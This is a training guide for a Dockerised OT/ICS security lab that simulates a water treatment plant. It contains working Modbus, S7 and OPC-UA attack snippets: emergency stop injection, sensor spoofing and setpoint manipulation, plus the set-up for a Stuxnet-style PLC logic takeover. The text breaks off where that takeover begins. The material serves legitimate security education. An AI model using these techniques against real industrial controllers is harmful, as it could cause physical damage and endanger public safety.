# OT Security Lab — Complete Guide

> **Educational use only.** All attacks target isolated Docker containers.

---

## Table of Contents

1. [What This Lab Is](#1-what-this-lab-is)
2. [Architecture](#2-architecture)
3. [Setup & Prerequisites](#3-setup--prerequisites)
4. [Starting the Lab](#4-starting-the-lab)
5. [Verifying Everything Works](#5-verifying-everything-works)
6. [The User Interfaces](#6-the-user-interfaces)
7. [The Attacker Workstation](#7-the-attacker-workstation)
8. [Traffic Capture](#8-traffic-capture)
9. [Lab 1 — Network Reconnaissance](#9-lab-1--network-reconnaissance)
10. [Lab 2 — Modbus Protocol Exploitation](#10-lab-2--modbus-protocol-exploitation)
11. [Lab 3 — Siemens S7 Reconnaissance](#11-lab-3--siemens-s7-reconnaissance)
12. [Lab 4 — OPC-UA Anonymous Access](#12-lab-4--opc-ua-anonymous-access)
13. [Lab 5 — OpenPLC Logic Manipulation (Stuxnet-Style)](#13-lab-5--openplc-logic-manipulation-stuxnet-style)
14. [Lab 6 — Denial of Service](#14-lab-6--denial-of-service)
15. [Lab 7 — Man-in-the-Middle ARP Spoofing](#15-lab-7--man-in-the-middle-arp-spoofing)
16. [Technical Reference](#16-technical-reference)
17. [Troubleshooting](#17-troubleshooting)

---

## 1. What This Lab Is

This lab simulates the OT/ICS network of a **water treatment plant** using six Docker containers. It's designed to teach the most common classes of industrial control system (ICS) attack:

| Class | What you learn |
|-------|----------------|
| Reconnaissance | How OT networks expose device type, firmware, and process data with zero authentication |
| Protocol exploitation | Modbus TCP, S7comm, and OPC-UA all lack authentication by default |
| Logic manipulation | Deploying a malicious PLC program — the "Stuxnet approach" |
| Denial of service | Why a DoS on a PLC has physical consequences unlike IT DoS |
| Man-in-the-middle | ARP spoofing to intercept and modify sensor data in-flight |

Every attack except the MitM can be run with a single command. The lab is self-contained — nothing reaches the internet.

---

## 2. Architecture

```
┌──────────────────────────────────────────────────────────────────────┐
│                    OT Network  192.168.10.0/24                       │
│                                                                      │
│  ┌─────────────┐  ┌─────────────┐  ┌─────────────┐  ┌───────────┐  │
│  │   OpenPLC   │  │   Conpot    │  │     RTU     │  │   FUXA    │  │
│  │  .10.10     │  │  .10.20     │  │  .10.30     │  │  .10.40   │  │
│  │             │  │             │  │             │  │           │  │
│  │ Modbus/502  │  │ S7comm/102  │  │ OPC-UA/4840 │  │ SCADA HMI │  │
│  │ Web IDE/    │  │ Modbus/502  │  │             │  │ Port 1881 │  │
│  │ Port 8080   │  │             │  │             │  │           │  │
│  │             │  │             │  │             │  │           │  │
│  │ Pump        │  │ Chemical    │  │ Remote      │  │ Operator  │  │
│  │ Station PLC │  │ Dosing Sim  │  │ Sensors     │  │ Display   │  │
│  └──────┬──────┘  └─────────────┘  └──────┬──────┘  └───────────┘  │
│         │                                  │                         │
│  ┌──────┴──────┐                  ┌────────┴────────┐               │
│  │  Simulator  │                  │                 │               │
│  │  .10.50     │◄─writes level───►│  writes sensors │               │
│  │  Physics    │                  │                 │               │
│  └─────────────┘                  └─────────────────┘               │
│                                                                      │
│  ┌─────────────┐                                                     │
│  │  Attacker   │  ← your shell lives here                           │
│  │  .10.100    │                                                     │
│  │  All tools  │                                                     │
│  └─────────────┘                                                     │
└──────────────────────────────────────────────────────────────────────┘
```

### Services

| Container | IP | Host Port(s) | Protocol | Simulates |
|-----------|-----|-------------|----------|-----------|
| `ot-plc` (OpenPLC) | 192.168.10.10 | `8080` (Web IDE), `5020`→502 | Modbus TCP | Pump Station PLC |
| `ot-conpot` (Conpot) | 192.168.10.20 | `10102`→102, `5021`→502 | S7comm + Modbus TCP | Siemens S7 Chemical Dosing |
| `ot-rtu` | 192.168.10.30 | `4840` | OPC-UA | Remote Sensor Unit |
| `ot-fuxa` (FUXA) | 192.168.10.40 | `1881` | HTTP | SCADA / HMI |
| `ot-simulator` | 192.168.10.50 | — | — | Water tank physics engine |
| `ot-attacker` | 192.168.10.100 | — | — | Pre-tooled attack workstation |

### How the Process Loop Works

```
Simulator (every 500ms)
  ├── reads pump_1_cmd and pump_2_cmd from OpenPLC (Modbus HR1026, HR1027)
  ├── calculates new tank level (fill rate 8 units/s, drain rate 1.5 units/s)
  ├── writes tank_level and inlet_flow to OpenPLC (Modbus HR1024, HR1025)
  └── updates RTU sensor nodes via OPC-UA

OpenPLC (every 100ms scan cycle)
  ├── reads tank_level (%MW0) and compares to setpoints
  ├── writes pump_1_cmd=1 if level < sp_low  (default 20%)
  ├── writes pump_1_cmd=0 if level > sp_high (default 80%)
  ├── writes pump_2_cmd=1 if level < 10% (backup/emergency)
  ├── sets alarm_high if level > 90%
  ├── sets alarm_low  if level < 10%
  └── increments scan_counter (diagnostic)
```

### Intentional Vulnerabilities

| Vulnerability | Device | Impact |
|--------------|--------|--------|
| No authentication | Modbus TCP (OpenPLC, Conpot) | Any host can read/write registers |
| No authentication | S7comm (Conpot) | CPU info, data blocks fully exposed |
| Anonymous access + no encryption | OPC-UA (RTU) | All sensor nodes readable and writable |
| Default credentials (`openplc`/`openplc`) | OpenPLC Web IDE | Full PLC programming access |
| All devices on same flat subnet | Entire network | ARP spoofing, MitM attacks |
| No Modbus write restrictions | OpenPLC | E-stop, setpoints, sensor data all writable |

---

## 3. Setup & Prerequisites

### Requirements

- **Docker Desktop** ≥ 4.0 (or Docker Engine + Compose v2)
- **~4 GB free disk** for images
- **~4 GB RAM** available to Docker
- **Wireshark** on your host (for traffic analysis in Labs 1 and 7)

### Apple Silicon (M1/M2/M3/M4)

OpenPLC and Conpot are `linux/amd64` images. They run under Rosetta 2 emulation automatically — no manual configuration needed. Consequences:

- **First `docker compose up --build`**: 10–15 minutes (downloads amd64 images + Rosetta JIT)
- **Subsequent starts**: 15–30 seconds
- OpenPLC compile/start adds another ~60 seconds inside the container
- All other containers (RTU, simulator, attacker) are native ARM64 and start instantly

---

## 4. Starting the Lab

```bash
git clone <repo-url>
cd OT-Lab

# Build images and start all containers
docker compose up --build
```

Watch the startup — OpenPLC needs to compile the PLC program before it's ready:

```bash
# In another terminal — follow OpenPLC startup
docker compose logs -f openplc
```

You'll see:
```
ot-plc  | [*] Compiling pump_station.st...
ot-plc  | ...Compilation finished successfully!
ot-plc  | [*] Starting PLC execution...
ot-plc  | GET /start_plc HTTP/1.1  302
ot-plc  | OpenPLC running
```

OpenPLC is ready when `docker compose ps` shows it as `(healthy)`:

```
NAME           STATUS                    PORTS
ot-plc         Up 2 minutes (healthy)    0.0.0.0:8080->8080/tcp, 0.0.0.0:5020->502/tcp
ot-simulator   Up 1 minute
ot-rtu         Up 2 minutes              0.0.0.0:4840->4840/tcp
ot-conpot      Up 2 minutes              0.0.0.0:10102->102/tcp, 0.0.0.0:5021->502/tcp
ot-fuxa        Up 2 minutes              0.0.0.0:1881->1881/tcp
ot-attacker    Up 1 minute
```

### Quick Access

| Resource | URL / Command |
|----------|--------------|
| OpenPLC Web IDE | http://localhost:8080 — login: `openplc` / `openplc` |
| FUXA SCADA | http://localhost:1881 |
| Attacker shell | `docker exec -it ot-attacker bash` |
| All logs | `docker compose logs -f` |
| Restart single service | `docker compose restart openplc` |
| Full reset | `docker compose down -v && docker compose up --build` |

---

## 5. Verifying Everything Works

Run this quick smoke-test from your host to confirm all four protocols are responding:

```bash
# 1. OpenPLC Modbus (port 5020 on host → 502 in container)
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('localhost', port=5020)
c.connect()
r = c.read_holding_registers(1024, 10, slave=1)
regs = r.registers
print(f'PLC OK — tank={regs[0]/10:.1f}%  sp_high={regs[6]}  scan_ctr={regs[9]}')
c.close()
"
# Expected: PLC OK — tank=XX.X%  sp_high=800  scan_ctr=NNNN (increasing)

# 2. OPC-UA RTU (port 4840)
python3 -c "
import asyncio
from asyncua import Client
async def check():
    async with Client('opc.tcp://localhost:4840/ot-lab/rtu/') as c:
        obj = await c.nodes.root.get_child(['0:Objects'])
        rtu = await obj.get_child(['2:RTU-001'])
        t = await (await rtu.get_child(['2:Temperature_TT101'])).read_value()
        print(f'RTU OK — Temperature={t:.1f}°C')
asyncio.run(check())
"

# 3. OpenPLC Web IDE
curl -s -o /dev/null -w 'OpenPLC Web IDE: HTTP %{http_code}\n' http://localhost:8080/

# 4. FUXA SCADA
curl -s -o /dev/null -w 'FUXA SCADA: HTTP %{http_code}\n' http://localhost:1881/
```

If any check fails, see [Troubleshooting](#17-troubleshooting).

> **Important: Modbus register offset.** This OpenPLC build maps `%MW` registers
> to Modbus holding registers starting at address **1024**, not 0.
> `%MW0 = HR1024`, `%MW9 = HR1033`. All lab scripts handle this automatically.
> If you write your own pymodbus code, always add 1024 to register numbers.

---

## 6. The User Interfaces

### OpenPLC Web IDE — http://localhost:8080

Login: `openplc` / `openplc`

The OpenPLC web interface gives you full control over the PLC:

**Dashboard** — Shows PLC status (Running / Stopped / Compiling), active program name, and uptime.

**Monitoring** — Live register view. Click *Start Monitoring* to see `%MW0`–`%MW9` update every scan cycle. This is the most direct way to watch the process.

**Programs** — Upload, compile, and deploy IEC 61131-3 programs. The active program is `pump_station.st`. You can:
  - Upload a new `.st` file → Compile → Start PLC to deploy it
  - This is exactly what `08_openplc_takeover.py` automates

**Hardware** — Shows the hardware configuration (Blank — no physical I/O, using Modbus TCP for everything).

**Users** — Change credentials here (the default `openplc`/`openplc` is the attack surface).

### FUXA SCADA — http://localhost:1881

FUXA is a web-based SCADA/HMI. On first visit it starts empty.

**To connect it to the PLC and see live data:**

1. Click the **pencil icon** (Edit mode) in the top-right
2. Go to **Connections** → **+** to add a device
3. Add a **Modbus TCP** connection:
   - Name: `Pump Station PLC`
   - Address: `192.168.10.10`
   - Port: `502`
   - Slave ID: `1`
4. Add tags for the registers you want to display:

   | Tag name | Register address | Type |
   |----------|-----------------|------|
   | `tank_level` | `1024` | Holding Register |
   | `pump_1_cmd` | `1026` | Holding Register |
   | `pump_2_cmd` | `1027` | Holding Register |
   | `alarm_high` | `1028` | Holding Register |
   | `alarm_low` | `1029` | Holding Register |
   | `sp_high` | `1030` | Holding Register |
   | `emergency_stop` | `1032` | Holding Register |

5. Add an **OPC-UA** connection for the RTU:
   - Address: `opc.tcp://192.168.10.30:4840/ot-lab/rtu/`
   - Browse and add temperature, pressure, flow rate nodes

6. Add gauges, trend charts, and alarm indicators to the canvas

FUXA saves its configuration in a Docker volume — it persists across restarts.

---

## 7. The Attacker Workstation

Enter the attacker container:

```bash
docker exec -it ot-attacker bash
```

You land in `/attacks` with all scripts in `scripts/`:

```
/attacks/scripts/
  00_scan.py              Lab 1  — Network scanner
  01_modbus_recon.py      Lab 2  — Read all PLC registers
  02_modbus_attack.py     Lab 2  — Modbus attack scenarios (4 modes)
  03_s7_recon.py          Lab 3  — Siemens S7 fingerprinting
  04_opcua_recon.py       Lab 4  — OPC-UA anonymous browse
  05_opcua_attack.py      Lab 4/5— OPC-UA false data injection
  06_dos.py               Lab 6  — Modbus TCP flood
  07_mitm.py              Lab 7  — ARP MitM + optional data modification
  08_openplc_takeover.py  Lab 5  — Deploy malicious PLC program
```

### Tools Available in the Container

| Tool | Use |
|------|-----|
| `python3` | All attack scripts |
| `pymodbus 3.6.4` | Modbus TCP client/server |
| `asyncua 1.1.0` | OPC-UA client |
| `python-snap7 1.3` | Siemens S7comm client |
| `scapy 2.5.0` | ARP spoofing, packet crafting |
| `requests 2.31.0` | HTTP (OpenPLC web API) |
| `nmap` | Network and protocol scanning |
| `tcpdump` | Packet capture |
| `nc` / `netcat` | Raw TCP connections, banner grabbing |
| `iptables` | Firewall rules (mitigation demos) |
| `ip`, `arp` | Network state inspection |

### Environment Variables

All scripts read their targets from environment variables set at container startup:

```bash
PLC_IP=192.168.10.10      # OpenPLC
PLC_PORT=502
CONPOT_IP=192.168.10.20   # Conpot
RTU_IP=192.168.10.30      # OPC-UA RTU
RTU_PORT=4840
FUXA_IP=192.168.10.40
```

Override any variable for testing:
```bash
PLC_IP=192.168.10.10 python3 scripts/01_modbus_recon.py
```

---

## 8. Traffic Capture

Capture traffic from inside the attacker container and analyse it in Wireshark on your host:

```bash
# Inside attacker container — capture all OT protocol traffic
tcpdump -i eth0 -w /tmp/ot_capture.pcap \
  '(port 502 or port 102 or port 4840)' &

# ... run some lab scripts or just wait 60 seconds ...

kill %1  # stop tcpdump

# From your HOST terminal — copy the pcap
docker cp ot-attacker:/tmp/ot_capture.pcap ~/Desktop/ot_capture.pcap

# Open in Wireshark
open ~/Desktop/ot_capture.pcap   # macOS
```

### Useful Wireshark Display Filters

| Filter | What you see |
|--------|-------------|
| `modbus` | All Modbus TCP traffic |
| `s7comm` | Siemens S7comm packets |
| `opcua` | OPC-UA traffic |
| `arp` | ARP announcements (including MitM poisoning) |
| `ip.addr == 192.168.10.50` | Simulator traffic only |
| `modbus.func_code == 16` | FC16 Write Multiple Registers (sensor writes) |
| `modbus.func_code == 3` | FC3 Read Holding Registers |

### Reading Modbus Packet Values in Wireshark

Click any `Write Multiple Registers` (FC16) packet from 192.168.10.50 → 192.168.10.10. Expand the `Modbus` layer:

```
Modbus
  Function Code: Write Multiple Registers (16)
  Reference Number: 1024          ← start address (%MW0 = tank_level)
  Word Count: 2                   ← writing 2 registers (level + flow)
  Byte Count: 4
  Register 1: 487                 ← tank_level = 487/10 = 48.7%
  Register 2: 45                  ← inlet_flow = 45 L/min
```

All values are **cleartext** — there is no encryption.

---

## 9. Lab 1 — Network Reconnaissance

**Difficulty:** ⭐ | **Time:** 20 min | **Scripts:** `00_scan.py`

### Objectives
- Discover all devices on the OT network
- Identify which industrial protocols each device exposes
- Capture live traffic and verify it's unencrypted

### Task 1.1 — Automated OT Scanner

```bash
# Enter attacker container first
docker exec -it ot-attacker bash

python3 scripts/00_scan.py
```

**Expected output:**
```
==============================================================
  OT Network Scanner — 192.168.10.0/24
==============================================================

  192.168.10.10  [UP]  OpenPLC
    ✓ 502/tcp   Modbus TCP
    ✓ 8080/tcp  OpenPLC Web IDE
       Banner: <html><head><title>OpenPLC Runtime</title>

  192.168.10.20  [UP]  Conpot
    ✓ 10201/tcp  S7comm (Conpot internal port)
    ✓ 5020/tcp   Modbus TCP (Conpot internal port)

  192.168.10.30  [UP]  RTU
    ✓ 4840/tcp  OPC-UA

  192.168.10.40  [UP]  FUXA SCADA
    ✓ 1881/tcp  FUXA SCADA
```

### Task 1.2 — nmap Protocol Detection

```bash
# Service detection across all OT ports
nmap -sV -p 102,502,4840,8080,1881 192.168.10.0/24

# Siemens S7 fingerprint (reveals CPU model, firmware, serial number)
nmap -p 102 --script s7-info 192.168.10.20

# Modbus device identification
nmap -p 502 --script modbus-discover 192.168.10.10
```

The `s7-info` script will reveal:
```
| s7-info:
|   Module: 6ES7 214-1BD23-0XB8
|   Version: 2.00.12
|   System Name: SIMATIC 300(1)
|   Module Type: CPU 315-2 PN/DP
|   Serial Number: S C-X4U421302009
```
This level of detail — from a single unauthenticated packet exchange — would allow an attacker to look up known CVEs for that exact firmware version.

### Task 1.3 — Manual Banner Grabbing

```bash
# Does the Modbus port respond to a raw TCP connect?
nc -vz 192.168.10.10 502

# Grab the OpenPLC web page
curl -s http://192.168.10.10:8080/ | grep '<title>'

# Full HTTP headers
curl -I http://192.168.10.10:8080/
```

### Task 1.4 — Passive Traffic Capture

```bash
# Background capture
tcpdump -i eth0 -w /tmp/recon.pcap &

# Wait 30 seconds for simulator traffic
sleep 30
kill %1

# Quick analysis
tcpdump -r /tmp/recon.pcap -n 'port 502' | head -20

# Count Modbus packets
echo "Modbus packets: $(tcpdump -r /tmp/recon.pcap -n 'port 502' 2>/dev/null | wc -l)"
echo "OPC-UA packets: $(tcpdump -r /tmp/recon.pcap -n 'port 4840' 2>/dev/null | wc -l)"
```

Copy to host and open in Wireshark (see [Section 8](#8-traffic-capture)).

In Wireshark with filter `modbus`, you'll see the FC16 Write packets from 192.168.10.50 → 192.168.10.10 every 500ms. The tank level value is **visible in plaintext** in every packet.

### Key Findings

| Finding | Security Risk |
|---------|--------------|
| Port 502 open on two devices, no auth | Modbus commands from any host on the subnet |
| Port 102/10201 open, no auth | S7 PLC readable without credentials |
| Port 4840, anonymous OPC-UA | All sensor data readable and writable |
| Port 8080, default credentials exposed | Full PLC reprogramming access |
| No encryption anywhere | Complete process visibility via passive sniffing |

---

## 10. Lab 2 — Modbus Protocol Exploitation

**Difficulty:** ⭐⭐ | **Time:** 30 min | **Scripts:** `01_modbus_recon.py`, `02_modbus_attack.py`

### Background

Modbus TCP (1979) has no authentication or encryption. Any host that can reach TCP port 502 can read and write all registers. It is still the most widely deployed industrial protocol. A Modbus TCP transaction:

```
Client → Server:  MBAP header (6 bytes) + Function Code + data
  FC3  — Read Holding Registers
  FC6  — Write Single Register
  FC16 — Write Multiple Registers
```

### Register Map (OpenPLC Pump Station)

> Modbus address = `%MW register number + 1024` (this OpenPLC build)

| Modbus Addr | %MW | Name | R/W | Default |
|-------------|-----|------|-----|---------|
| HR1024 | %MW0 | `tank_level` | R (simulator writes) | — |
| HR1025 | %MW1 | `inlet_flow` | R (simulator writes) | — |
| HR1026 | %MW2 | `pump_1_cmd` | R (PLC writes) | 0 |
| HR1027 | %MW3 | `pump_2_cmd` | R (PLC writes) | 0 |
| HR1028 | %MW4 | `alarm_high` | R (PLC writes) | 0 |
| HR1029 | %MW5 | `alarm_low` | R (PLC writes) | 0 |
| HR1030 | %MW6 | `setpoint_high` | **W** | 800 |
| HR1031 | %MW7 | `setpoint_low` | **W** | 200 |
| HR1032 | %MW8 | `emergency_stop` | **W** | 0 |
| HR1033 | %MW9 | `scan_counter` | R (PLC writes) | — |

### Task 2.1 — Read All Registers

```bash
python3 scripts/01_modbus_recon.py
```

**Expected output:**
```
  Addr    Name                   Type             Raw     Value
  -------------------------------------------------------------------
  HR1024  tank_level             Process Input    487     48.7%  (487/1000)
  HR1025  inlet_flow             Process Input    45      45 L/min
  HR1026  pump_1_cmd             PLC Output       1       ON
  HR1027  pump_2_cmd             PLC Output       0       OFF
  HR1028  alarm_high             PLC Output       0       OK
  HR1029  alarm_low              PLC Output       0       OK
  HR1030  setpoint_high          Config           800     800  (80%)
  HR1031  setpoint_low           Config           200     200  (20%)
  HR1032  emergency_stop         Safety           0       OFF
  HR1033  scan_counter           Diagnostic       1247    1247
```

Live mode (refreshes every second):
```bash
python3 scripts/01_modbus_recon.py --live
```

A rising scan_counter confirms the PLC is executing its 100ms scan cycle. If scan_counter is frozen, the PLC has halted.

### Task 2.2 — Write Your Own Modbus Client

```python
# Read
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('192.168.10.10', port=502)
c.connect()
r = c.read_holding_registers(1024, count=10, slave=1)  # %MW0..9
print('Registers:', r.registers)
c.close()
"

# Write a single register (emergency stop)
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('192.168.10.10', port=502)
c.connect()
c.write_register(1032, 1, slave=1)   # %MW8 = emergency_stop = 1
print('Written — reading back:', c.read_holding_registers(1032, 1, slave=1).registers)
c.close()
"

# Restore it
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('192.168.10.10', port=502); c.connect()
c.write_register(1032, 0, slave=1)
print('E-stop cleared')
c.close()
"
```

### Task 2.3 — Attack 1: Emergency Stop Injection

```bash
python3 scripts/02_modbus_attack.py 1
```

Expected output:
```
[ATTACK 1] Emergency Stop Injection
  Writing HR8 = 1  (emergency_stop)
  Before: Pump1=ON   Level=48.7%  EStop=0
  After:  Pump1=OFF  Level=47.9%  EStop=1
  ✓ Attack successful — pump stopped
  Tank drains at 1.5 units/s — empties in ~320s
```

The PLC logic immediately obeys the E-stop: both pumps go to 0 on the next scan cycle (within 100ms). Tank begins draining at 1.5 units/s.

### Task 2.4 — Attack 2: Sensor Data Manipulation

```bash
# Restore normal operation first
python3 scripts/02_modbus_attack.py 4

# Run sensor spoof (runs for 15s)
python3 scripts/02_modbus_attack.py 2
```

This writes HR1024=950 (fake 95% full) every 500ms. The PLC believes the tank is almost full and keeps the pump off. Meanwhile the real tank continues draining. The FUXA display shows 95% the entire time.

### Task 2.5 — Attack 3: Setpoint Manipulation

```bash
python3 scripts/02_modbus_attack.py 4   # restore first
python3 scripts/02_modbus_attack.py 3
```

Expected output:
```
[ATTACK 3] Setpoint Manipulation
  Before: sp_high=800  sp_low=200
  After:  sp_high=990  sp_low=10
  ✓ Tank will fill to 99% before pump stops.
  This is a 'slow burn' attack — may not be noticed for hours.
```

Watch in live mode: `python3 scripts/01_modbus_recon.py --live`. The pump won't stop until the tank hits 99%. Alarm_high fires at 90% (900/1000) — visible — but the pump keeps running until 990. A real tank would overflow.

Restore: `python3 scripts/02_modbus_attack.py 4`

### Task 2.6 — Bonus: Raw Packet Crafting

No library — pure sockets. This is the actual bytes sent on the wire:

```python
python3 -c "
import socket, struct

# FC3: Read 10 holding registers starting at 1024
tid, proto, length, unit = 1, 0, 6, 1
fc, start, count = 3, 1024, 10
pkt = struct.pack('>HHHBBHH', tid, proto, length, unit, fc, start, count)
print('Sent (hex):', pkt.hex())

s = socket.socket()
s.connect(('192.168.10.10', 502))
s.send(pkt)
resp = s.recv(256)
print('Recv (hex):', resp.hex())

data = resp[9:]
regs = struct.unpack(f'>{len(data)//2}H', data)
print('Registers:', regs)
s.close()
"
```

You can see every byte of the Modbus frame. There is no challenge-response, no token, no session — just a flat request/response.

---

## 11. Lab 3 — Siemens S7 Reconnaissance

**Difficulty:** ⭐⭐ | **Time:** 25 min | **Scripts:** `03_s7_recon.py`

### Background

S7comm is Siemens' proprietary protocol for S7-300/400/1200/1500 PLCs, running over TCP port 102 via ISO-TSAP transport. S7-300/400 devices have **no authentication** at all. The Conpot container simulates a Siemens S7-315-2 PN/DP ("Chemical Dosing Station").

### Task 3.1 — nmap Fingerprint

```bash
# From attacker container
nmap -p 102 --script s7-info 192.168.10.20
```

Expected output:
```
102/tcp open  iso-tsap
| s7-info:
|   Module: 6ES7 214-1BD23-0XB8
|   Version: 2.00.12
|   System Name: SIMATIC 300(1)
|   Module Type: CPU 315-2 PN/DP
|   Serial Number: S C-X4U421302009
|   Copyright: Original Siemens Equipment
```

This output from a single unauthenticated exchange reveals exact model and firmware. An attacker would cross-reference this against known CVEs (Siemens publishes ProductCERT advisories for each model/firmware combination).

### Task 3.2 — Full S7 Recon

```bash
python3 scripts/03_s7_recon.py
```

Expected output:
```
  [*] Connecting via S7comm (port 10201)...
  [+] Connected — no credentials required

  [*] Reading CPU information:
    Module type    6ES7 214-1BD23-0XB8
    Serial #       S C-X4U421302009
    AS name        SIMATIC 300(1)

  [*] Reading DB1 (Chemical Dosing Station data):
    Offset   Name                 Raw    Decoded
    DBB0     chemical_level       72     72%
    DBB1     dosing_pump          1      ON
    DBB3     ph_value             71     pH 7.1
    DBB5     emergency_stop       0      OFF
    DBB6     alarm_low_chem       0      OK
```

### Task 3.3 — Manual python-snap7 Exploration

```python
python3 << 'EOF'
from snap7.client import Client as S7Client
from snap7.types import Areas

c = S7Client()
c.connect('192.168.10.20', 0, 1, 10201)   # rack=0, slot=1, port=10201

# Read 8 bytes from DB1 (Data Block 1, offset 0)
raw = bytearray(c.read_area(Areas.DB, 1, 0, 8))
print("DB1 raw bytes:", raw.hex())

fields = {
    0: ("chemical_level", lambda v: f"{v}%"),
    1: ("dosing_pump",    lambda v: "ON" if v else "OFF"),
    3: ("ph_value",       lambda v: f"pH {v/10:.1f}"),
    5: ("emergency_stop", lambda v: "ACTIVE" if v else "OFF"),
}
for offset, (name, decode) in fields.items():
    print(f"  {name}: {decode(raw[offset])}")

# Attempt a write (Conpot may restrict it)
try:
    c.write_area(Areas.DB, 1, 5, bytes([1]))   # set emergency_stop
    print("Write succeeded — no protection!")
except Exception as e:
    print(f"Write blocked by Conpot: {e}")

c.disconnect()
EOF
```

On a real unprotected S7-300, the write would succeed. `c.plc_stop()` would halt the PLC entirely.

### Task 3.4 — Cross-Protocol Comparison

Read from both PLCs simultaneously:

```python
python3 << 'EOF'
from snap7.client import Client as S7Client
from snap7.types import Areas
from pymodbus.client import ModbusTcpClient

# OpenPLC via Modbus
mb = ModbusTcpClient('192.168.10.10', port=502)
mb.connect()
regs = mb.read_holding_registers(1024, 10, slave=1).registers
mb.close()

# Conpot via S7
s7 = S7Client()
s7.connect('192.168.10.20', 0, 1, 10201)
db1 = bytearray(s7.read_area(Areas.DB, 1, 0, 8))
s7.disconnect()

print("=== OpenPLC (Modbus TCP, unauthenticated) ===")
print(f"  Tank level:  {regs[0]/10:.1f}%")
print(f"  Pump status: {'ON' if regs[2] else 'OFF'}")
print(f"  sp_high:     {regs[6]}")

print("\n=== Conpot S7 (S7comm, no auth) ===")
print(f"  Chemical:    {db1[0]}%")
print(f"  Dosing pump: {'ON' if db1[1] else 'OFF'}")
print(f"  pH:          {db1[3]/10:.1f}")
EOF
```

---

## 12. Lab 4 — OPC-UA Anonymous Access

**Difficulty:** ⭐⭐ | **Time:** 25 min | **Scripts:** `04_opcua_recon.py`, `05_opcua_attack.py`

### Background

OPC-UA is the modern ICS interoperability standard (IEC 62541). It supports certificates, encryption, and authentication — but security is **optional**. Many field deployments use `SecurityMode = None` with anonymous access because PKI management in OT environments is complex and legacy tools don't support it. Our RTU is a realistic example of this misconfiguration.

RTU endpoint: `opc.tcp://192.168.10.30:4840/ot-lab/rtu/`

### Task 4.1 — Anonymous Browse

```bash
python3 scripts/04_opcua_recon.py 2>&1 | head -60
```

Expected:
```
  OPC-UA Recon  —  RTU @ opc.tcp://192.168.10.30:4840/ot-lab/rtu/
  [+] Connected as Anonymous — no credentials needed

  Server security configuration:
    Policy: None                  Mode: 1

  RTU-001
    Temperature_TT101  = 22.57 °C
    Pressure_PT201     = 1.161 bar
    FlowRate_FT301     = 45.4 L/min
    Level_LT401        = 51.2 %
    Vibration_VT501    = 1.02 mm/s
    Status_ST601       = 0 (OK)
```

### Task 4.2 — Write a Custom OPC-UA Browser

```python
python3 << 'EOF'
import asyncio
from asyncua import Client

async def browse():
    async with Client("opc.tcp://192.168.10.30:4840/ot-lab/rtu/") as c:
        print(f"Connected — no auth, policy=None")
        rtu = await (await c.nodes.root.get_child(["0:Objects"])).get_child(["2:RTU-001"])
        for sensor in ["Temperature_TT101", "Pressure_PT201", "FlowRate_FT301",
                        "Level_LT401", "Vibration_VT501", "Status_ST601"]:
            val = await (await rtu.get_child([f"2:{sensor}"])).read_value()
            print(f"  {sensor:<28} = {val}")

asyncio.run(browse())
EOF
```

### Task 4.3 — Anonymous Write Attack

```bash
python3 scripts/05_opcua_attack.py
```

Expected output:
```
  Original values:
    Temperature: 22.57 °C
    Pressure:    1.1614 bar
    Flow:        45.4 L/min

  [*] Injecting false sensor data...
      Temperature → 55.0 °C   (critical over-temperature)
      Pressure    → 3.1 bar   (over-pressure)
      Flow        → 0.0 L/min (no flow — pump failure)
      Status      → 2 (ALARM)

  Verified in OPC-UA server:
    Temperature: 55.0 °C   ← write succeeded, no auth required
    Pressure:    3.1 bar
    Flow:        0.0 L/min
    Status:      ALARM

  ✓ Anonymous write succeeded
  Holding for 15s then restoring...
```

Watch FUXA SCADA (http://localhost:1881) during the 15-second window if you've added OPC-UA tags — it will show all sensors in critical alarm.

### Task 4.4 — Covert Subscription (Passive Monitoring)

Instead of polling, subscribe to receive updates automatically:

```python
python3 << 'EOF'
import asyncio
from asyncua import Client
from asyncua.common.subscription import SubHandler

class PrintHandler(SubHandler):
    def datachange_notification(self, node, val, data):
        print(f"  Change notification: {node.nodeid} = {val}")

async def monitor():
    async with Client("opc.tcp://192.168.10.30:4840/ot-lab/rtu/") as c:
        rtu = await (await c.nodes.root.get_child(["0:Objects"])).get_child(["2:RTU-001"])
        level = await rtu.get_child(["2:Level_LT401"])
        flow  = await rtu.get_child(["2:FlowRate_FT301"])

        sub = await c.create_subscription(500, PrintHandler())  # 500ms interval
        await sub.subscribe_data_change([level, flow])
        print("Subscribed — receiving live process data (Ctrl+C to stop):")
        try:
            await asyncio.sleep(30)
        except KeyboardInterrupt:
            pass
        await sub.delete()

asyncio.run(monitor())
EOF
```

A subscription uses a single persistent TCP connection. Unlike polling (one connection per read), it generates less traffic and may be harder to spot in firewall logs.

---

## 13. Lab 5 — OpenPLC Logic Manipulation (Stuxnet-Style)

**Difficulty:** ⭐⭐⭐ | **Time:** 35 min | **Scripts:** `08_openplc_takeover.py`

### Background

Previous labs sent commands *to* the PLC from the outside. This lab attacks the PLC itself — replacing the control logic. The attack is modelled on Stuxnet (2010), which modified Siemens S7 programs to overdrive uranium centrifuges while reporting normal operation to operators.

**Why this is the highest-impact class of ICS attack:**

| Attack | Scope | Persistence | Detectable via Modbus? |
|--------|-------|------------|----------------------|
| Modbus command injection (Lab 2) | Lasts until cleared | Until someone writes the right value | Registers look wrong |
| PLC logic manipulation (this lab) | Every scan, forever | Persists until someone redeploys | Registers look normal — alarms silenced |

### Exploring the Web IDE Before the Attack

Open http://localhost:8080 and login with `openplc` / `openplc`.

- **Dashboard** — confirm PLC is Running, program is `pump_station.st`
- **Monitoring** — watch `%MW0` (tank_level) and `%MW9` (scan_counter) update live
- **Programs** — view the `pump_station.st` source. Note the alarm logic:
  ```
  IF tank_level > 900 THEN alarm_high := 1; ELSE alarm_high := 0; END_IF;
  ```

### What the Malicious Program Changes

| Feature | Legitimate program | Malicious program |
|---------|-------------------|------------------|
| `sp_high` | 800 (80%) | 990 (99%) |
| `sp_low` | 200 (20%) | 10 (1%) |
| `alarm_high` | Fires when level > 90% | **Always forced to 0** |
| `alarm_low` | Fires when level < 10% | **Always forced to 0** |
| Pump logic | Normal | Normal (alarms are the sabotage) |

The tank fills to 99% before the pump stops. No alarm fires. An operator watching FUXA sees... nothing. Normal operation. Until the tank physically overflows.

### Task 5.1 — Run the Takeover Attack

```bash
